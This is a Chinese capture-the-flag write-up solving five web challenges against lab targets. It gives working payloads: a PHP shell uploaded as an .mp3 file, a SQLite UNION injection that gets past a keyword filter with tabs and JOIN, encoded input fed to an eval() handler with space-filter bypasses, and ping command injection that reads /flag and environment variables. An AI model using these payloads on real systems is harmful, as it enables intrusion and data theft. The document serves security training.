# WEEK2 WEB WRITE UP

## 白帽小K的故事（1）
访问：http://靶机地址/

1. 过剧情，点击按钮进入关卡界面 http://靶机地址/music/ ,发现网页是一个音乐播放器，且可以上传文件
2. 点击提示。进入http://靶机地址/hint， 发现提示`前端`，`接口`,`文件上传`
3. 返回关卡界面，查看前端代码，发现提示
   
        // TODO：
            // 小岸同学到时候记得把这个函数删掉
            async function fetchload(file) {
                try {
                    const res = await fetch('/v1/onload', {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
                        body: `file=${encodeURIComponent(file)}`
                    });
                    const data = await res.json();
                    if (data.success) {
                        console.log('File content:', data.success);
                    } else {
                        console.error('Error loading file:', data.error);
                    }
                } catch (e) {
                    console.error('Request failed', e);
                }
            }
    该函数可以读取文件并返回文件执行内容，于是我们尝试文件上传

4. 创造一个测试文件test.mp3：

        <?php
        system(whoami);
    执行`fetchload(test.mp3)`返回 
    > www-data

    成功，那么我们就可以通过执行上传的文件来获取flag

5. 首先创造一个flag.mp3，我们需要返回常用的几个用于隐藏flag的文件内容，这个php的内容应该是这样的：

        <?php
        echo "环境变量";
        system("env"); #查询环境变量
        echo "/flag";
        system("cat /flag"); #读取并显示根目录下名为flag的文件内容
        echo "/flag.txt";
        system("cat /flag.txt");
        echo "/flag.php";
        system("cat /flag.php");
        echo "pwd";
        system("pwd"); #显示当前所在目录的完整路径
        echo "ls";
        system("ls -la /"); #以详细格式列出根目录下的所有文件和目录
        ?>

    执行`fetchload(test.mp3)`返回 
    >**环境变量**
    >APACHE_CONFDIR=/etc/apache2
    >HOSTNAME=engine-1
    >PHP_INI_DIR=/usr/local/etc/php
    >ECI_CONTAINER_TYPE=normal
    >SHLVL=1
    >PHP_LDFLAGS=-Wl,-O1 -pie
    >APACHE_RUN_DIR=/var/run/apache2
    >ICQ_FLAG=**flag{Flag内容}**
    >PHP_CFLAGS=-fstack-protector-strong -fpic -fpie -O2 -D_LARGEFILE_SOURCE >-D_FILE_OFFSET_BITS=64
    >PHP_VERSION=7.4.33
    >……
    >**/flag**
    >**flag{Flag内容}**
    >**/flag.txt**
    >**/flag.php**
    >**pwd**
    >/var/www/html
    >**ls**
    >total 84
    >drwxr-xr-x   1 root root 4096 Oct  8 15:41 .
    >drwxr-xr-x   1 root root 4096 Oct  8 15:41 ..
    >drwxr-xr-x   1 root root 4096 Nov 15  2022 bin
    >……

可见查询环境变量和访问/flag都返回了flag，两个flag内容相同，尝试提交，成功

---

## 搞点哦润吉吃吃橘
访问 http://靶机地址/

### 第一关
进入登录界面，尝试SQL注入`‘OR’1'='1`，失败
查看界面源代码，发现提示
>\<!-- 唔...这个密码有点难记，但是我已经记好了 Doro/Doro_nJlPVs_@123 -->

输入账号Doro，密码Doro_nJlPVs_@123，成功登录。进入第二关 http://靶机地址/home
### 第二关
主界面要求计算，点击<button>开始验证</button>出现一个算式，计算难度大，3s内人工计算不现实，又看到提示抓包，打开bp，重复前文操作，可以看到一个POST方法发往/start_challenge的包，那么我们尝试进入http://靶机地址/start_challenge ,用hackbar选择POST方法进行访问，无需请求体，获得内容类似：
>{
"expression": "token = (1759997443 * 52741) ^ 0xfd7ff9",
"hint": "doro\u8bb0\u5f97\u8fd9\u91cc\u4f1a\u5728session\u91cc\u9762\u6dfb\u52a0\u9a8c\u8bc1\u53c2\u6570, \u4e5f\u8bb8Set-Cookie\u53ef\u4ee5\u5e2e\u52a9\u6211\u4eec......",
"multiplier": 52741,
"xor_value": "0xfd7ff9"
}

结合原网页表达式格式`token = (int(time.time()) * multiplier) ^ xor_value`，可知，需要算的token=(时间戳*multiplier(在start_challenge的json里))^xor_value(在start_challenge的json里)，以及获得提示
>hint:"doro记得这里会在session里面添加验证参数, 也许Set-Cookie可以帮助我们......"

可知我们需要获取cookie,为保证同一界面，我们利用控制台执行js程序自动计算token并且提交；

    async function solveChallenge() {
        const baseUrl = 'http://靶机地址';
        
        //NIKKE启动(
        const start = await fetch(`${baseUrl}/start_challenge`, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
            },
            credentials: 'include'  //用于上传cookie
        });
        const data = await start.json();
        
        //计算token
        const timestamp = parseInt(data.expression.match(/\((\d+) \*/)[1]);//获取“(”以后，“*”以前的内容
        const multiplier = data.multiplier;
        const xorValue = parseInt(data.xor_value, 16);  //转化为16进制数 
        const token = Number((BigInt(timestamp) * BigInt(multiplier)) ^ BigInt(xorValue));  
        //因为int精度较小，计算结果精度缺失，此处我们使用BigInt计算，以保证结果正确
        
        //提交验证
        const verify = await fetch(`${baseUrl}/verify_token`, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
            },
            credentials: 'include',
            body: JSON.stringify({ token: token })
        });
        const result = await verify.json();
        if (result.success) {
            console.log(`Flag: ${result.flag}`);
        } else {
            console.log(`failure`);
        }
    }
    //启动！！！
    solveChallenge();
控制台显示flag，提交验证，成功
    
---

## 小E的管理系统
访问：http://靶机地址/

看到服务器访问页面，输入1，提交，返回服务器1的CPU使用率和内存使用率
进入开发者工具，查看网页源码可知，刚刚的查询语句，查询过程是向http://靶机地址/query.php?id=1 传参，直接访问地址可见json格式文本
>[{"id":1,"cpu":"23%","ram":"45%","status":"Online","lastChecked":"2025-10-09 11:02:41"}]

尝试常见注入语句`1' OR '1'='1`报错`{"error":"Firewall blocked"}`；说明传入参数被防火墙(waf)拦截，直接尝试`id=%20`即id=空格，被拦截，再尝试`id=%27`即id='，被拦截。
类似语句多次尝试可获得waf的拦截名单
| 黑名单     | 绕过方式                                                           |
| ---------- | ------------------------------------------------------------------ |
| “ ”(空格)  | 可以通过 **(表达式)** 和 **空白符**（较为常见的比如制表符%09）绕过 |
| '(单引号)  | **16进制写法** 或 **SUBSTR()** 函数绕过                            |
| "(双引号)  | 无需绕过                                                           |
| ,(逗号)    | **JOIN**或**FROM**绕过                                             |
| /(斜杠)    | 无需绕过                                                           |
| ;(分号)    | 无需绕过                                                           |
| +(加号)    | 无需绕过                                                           |
| =(等于号)  | 使用**LIKE**， **>** 或 **<** 来绕过                               |
| --(注释符) | 无需绕过                                                           |

接下来开始构造查询语句：
首先尝试获取数据库版本，查询`version()`，因为原查询有5列，此处的联合查询也应当补齐5列
>1%09UNION%09SELECT%09*%09FROM(SELECT%09version())%09JOIN%09(SELECT%091)%09JOIN%09(SELECT%092)%09JOIN%09(SELECT%093)%09JOIN%09(SELECT%094)

>原为`1 UNION SELECT * FROM(SELECT VERSION()),1,2,3,4`

>{"error":"database error: Unable to prepare statement: no such function: version"}

报错,怀疑这个数据库不是**MySQL**,而是**SQLite**，那么查询`sqlite_version()`：
>1%09UNION%09SELECT%09*%09FROM(SELECT%09sqlite_version())%09JOIN%09(SELECT%091)%09JOIN%09(SELECT%092)%09JOIN%09(SELECT%093)%09JOIN%09(SELECT%094)

>原为`1 UNION SELECT * FROM(SELECT sqlite_version()),1,2,3,4`

成功，返回
>[{"id":"**3.46.1**","cpu":1,"ram":2,"status":3,"lastChecked":4}]
>(其中3.46.1为sqlite版本)

那么接下来查询表名，在SQLite的系统表sqlite_master中刚好有5列，一般由type,name,tbl_name,rootpage,sql组成，所以直接查询
>1%09UNION%09SELECT%09*%09FROM%09sqlite_master

>原为`1 UNION SELECT * FROM sqlite_master`

返回：

      {"id":"index","cpu":"sqlite_autoindex_sys_config_1","ram":"sys_config","status":4,"lastChecked":null}
      {"id":"table","cpu":"node_status","ram":"node_status","status":2,"lastChecked":"CREATE TABLE node_status (\n    node_id INTEGER PRIMARY KEY,\n    cpu_usage VARCHAR(10),\n    ram_usage VARCHAR(10),\n    status VARCHAR(15) CHECK(status IN ('Online','Offline','Maintenance')),\n    last_checked DATETIME DEFAULT CURRENT_TIMESTAMP\n)"}
      {"id":"table","cpu":"sqlite_sequence","ram":"sqlite_sequence","status":5,"lastChecked":"CREATE TABLE sqlite_sequence(name,seq)"}
      {"id":"table","cpu":"sys_config","ram":"sys_config","status":3,"lastChecked":"CREATE TABLE sys_config (\n    id INTEGER PRIMARY KEY AUTOINCREMENT,\n    config_key VARCHAR(50) UNIQUE,\n    config_value TEXT\n)"}

阅读返回内容可知：
| 类型 | 名称                          | 列名1   | 列名2      | 列名3        | 列名4  | 列名5        |
| ---- | ----------------------------- | ------- | ---------- | ------------ | ------ | ------------ |
| 索引 | sqlite_autoindex_sys_config_1 | ---     | ---        | ---          | ---    | ---          |
| 表   | node_status                   | node_id | cpu_usage  | ram_usage    | status | last_checked |
| 表   | sqlite_sequence               | ---     | ---        | ---          | ---    | ---          |
| 表   | sys_config                    | id      | config_key | config_value | ---    | ---          |

显然，flag肯定在表**node_status**或表**sys_config**中，那么接下来我们打印两个表中所有的数据：
1. 先是表node_status，查询
   >1%09UNION%09SELECT%09*%09FROM%09node_status

   >原为`1 UNION SELECT * FROM node_status`
   
   返回

         {"id":1,"cpu":"23%","ram":"45%","status":"Online","lastChecked":"2025-10-09 12:13:48"}
         {"id":2,"cpu":"67%","ram":"82%","status":"Online","lastChecked":"2025-10-09 12:13:48"}
         {"id":3,"cpu":"5%","ram":"18%","status":"Maintenance","lastChecked":"2025-10-09 12:13:48"}
         {"id":4,"cpu":"54%","ram":"38%","status":"Online","lastChecked":"2025-10-09 12:13:48"}
         {"id":5,"cpu":"99%","ram":"87%","status":"Online","lastChecked":"2025-10-09 12:13:48"}
         {"id":6,"cpu":"26%","ram":"25%","status":"Maintenance","lastChecked":"2025-10-09 12:13:48"}
         {"id":7,"cpu":"78%","ram":"76%","status":"Online","lastChecked":"2025-10-09 12:13:48"}
         {"id":8,"cpu":"-","ram":"-","status":"Offline","lastChecked":"2025-10-09 12:13:48"}
         {"id":9,"cpu":"61%","ram":"82%","status":"Maintenance","lastChecked":"2025-10-09 12:13:48"}

   没有flag
2. 然后是表sys_config，查询
   >1%09UNION%09SELECT%09*%09FROM(SELECT%09*%09FROM%09sys_config)JOIN(SELECT%091)JOIN(SELECT%092)

   >原为`1 UNION SELECT * FROM (SELECT * FROM sys_config),1,2`

   返回
   
         {"id":2,"cpu":"flag","ram":"flag{Flag值}","status":1,"lastChecked":2}

获得flag，尝试提交，成功

---

## 真的是签到诶
访问http://靶机地址/

网页直接给出源码，阅读源码

<img src="image-1.png" alt="php" style="width: 300px; height: auto;" >

    
可知我们需要用**POST**方法传参**cipher**，**cipher**会进行**base64解码**，**atbash解码**，**删除空格**，**rot13解码**，变为**encoded**，然后执行 **@eval($encoded)**；

那么这道题就变成了如何制作cipher。已知一串明文在通过两次atbash加密后形成的密码与原明文一样，通过两次rot13加密后形成的密码也与原明文一样，我们选择工具https://cyberchef.org/ 来制作密码cipher，先尝试`phpinfo();`界面如下![cyberchef](cyberchef.png)

获得密码：**eGZ4ZXpoeSgpOw==**

利用hackbar进行传参，单击EXECUTE执行![hackbar](image.png)

可以看到界面显示了如下内容![phpinfo](phpinfo.png)

那么说明这样制作cipher是可行的

然后尝试`system(env);`返回内容中没有flag，于是尝试`system('cat /flag');`,但是后续解码会删除空格，需要替代空格,一般有如下方法
1. 已知php中“**.**”可以作为字符串连接符，而'cat /flag'是字符串，那么`'cat'.chr(32).'/flag'`，在解码完后执行`chr(32)`生成空格，即可替代`'cat /flag'`
2. 同理，制表符`chr(9)`也可以替代空格
3. 使用重定向符`<`替代，`'cat</flag'`,意思是打开 **/flag**文件，将里面的内容传给cat并输出

使用以上任何一种方法替代，然后传参`cipher=system(修改内容);`，即可获得flag，尝试提交，成功

---

# DD加速器
访问 http://靶机地址/
点击<button>开始体检</button>；输出：

    PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.
    64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.025 ms

    --- 127.0.0.1 ping statistics ---
    1 packets transmitted, 1 received, 0% packet loss, time 0ms
    rtt min/avg/max/mdev = 0.025/0.025/0.025/0.000 ms
    
网页中可更改项目有
* 游戏大区
* 加速模式
* 目标地址（默认127.0.0.1）

尝试发现更改游戏大区和加速模式并无意义

查看到
>提示：本结果由系统命令 ping 产生

怀疑输入地址后点击开始体验会执行`ping 目标地址`，并输出全部内容

已知可以用 **;** 来分隔每个可执行语句，输入`127.0.0.1;whoami`,发现输出内容多了一条：
>www-data

确定可行，那么输入`127.0.0.1;cat /flag`,输出：
>flag{not_here!}

格式类似，尝试提交，失败

开始尝试一些经典的flag隐藏处，首先尝试环境变量，输入`127.0.0.1;env`，输出：

>PHP_EXTRA_CONFIGURE_ARGS=--with-apxs2 --disable-cgi
>APACHE_CONFDIR=/etc/apache2
>HOSTNAME=engine-1
>PHP_INI_DIR=/usr/local/etc/php
>ECI_CONTAINER_TYPE=normal
>SHLVL=1
>PHP_EXTRA_BUILD_DEPS=apache2-dev
>PHP_LDFLAGS=-Wl,-O1 -pie
>APACHE_RUN_DIR=/var/run/apache2
>ICQ_FLAG=**flag{Flag内容}**
>PHP_CFLAGS=-fstack-protector-strong -fpic -fpie -O2 >-D_LARGEFILE_SOURCE -D_FILE_OFFSET_BITS=64
>PHP_VERSION=7.2.34
>……

找到flag，格式类似，尝试提交，成功